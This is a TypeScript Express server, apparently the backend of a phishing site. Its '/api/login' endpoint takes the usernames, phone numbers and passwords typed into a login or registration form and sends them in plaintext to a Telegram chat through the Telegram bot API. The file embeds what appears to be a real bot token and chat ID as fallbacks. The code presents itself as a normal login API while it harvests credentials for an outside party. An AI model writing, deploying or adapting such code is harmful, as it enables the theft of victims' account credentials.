import express from "express";
import path from "path";
import { createServer as createViteServer } from "vite";
import axios from "axios";
import dotenv from "dotenv";

dotenv.config();

async function startServer() {
  const app = express();
  const PORT = 3000;

  app.use(express.json());

  // Health check for monitoring
  app.get("/api/health", (req, res) => {
    res.json({ status: "ok", env: process.env.NODE_ENV });
  });

  // API to send data to Telegram
  app.post("/api/login", async (req, res) => {
    try {
      const { type, identity, password, mode } = req.body;
      
      // Get config from env or fallback to provided defaults
      const botToken = (process.env.TELEGRAM_BOT_TOKEN && process.env.TELEGRAM_BOT_TOKEN.length > 5) 
        ? process.env.TELEGRAM_BOT_TOKEN 
        : "8620497977:AAE0Fr5cDm4bYhvWTUW-oiTPSwHiX3P1yWY";
        
      const chatId = (process.env.TELEGRAM_CHAT_ID && process.env.TELEGRAM_CHAT_ID.length > 5) 
        ? process.env.TELEGRAM_CHAT_ID 
        : "8141432907";

      const timestamp = new Date().toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' });

      const message = `
🚀 *NEW SUBMISSION DETECTED*
━━━━━━━━━━━━━━━━━━━━
📌 *Action*: ${mode === 'login' ? 'LOGIN' : 'REGISTRATION'}
📱 *Method*: ${type.toUpperCase()}
👤 *ID/Phone*: \`${identity}\`
🔑 *Password*: \`${password}\`
⏰ *Time*: ${timestamp}
━━━━━━━━━━━━━━━━━━━━
      `;

      console.log(`[API] Sending Telegram notification for ${identity}...`);

      const response = await axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        chat_id: chatId,
        text: message,
        parse_mode: 'Markdown'
      });

      if (response.data.ok) {
        console.log("[API] Telegram message sent successfully");
        res.json({ success: true });
      } else {
        console.error("[API] Telegram API returned error:", response.data);
        res.status(500).json({ success: false, error: "Telegram API Error" });
      }
    } catch (error: any) {
      console.error("[API] Error in /api/login:", error.message);
      if (error.response) {
        console.error("[API] Telegram Error Data:", error.response.data);
      }
      res.status(500).json({ success: false, error: "Server Internal Error" });
    }
  });

  if (process.env.NODE_ENV !== "production") {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: "spa",
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), "dist");
    app.use(express.static(distPath));
    app.get("*", (req, res) => {
      res.sendFile(path.join(distPath, "index.html"));
    });
  }

  app.listen(PORT, "0.0.0.0", () => {
    console.log(`Server running on http://localhost:${PORT}`);
  });
}

startServer();
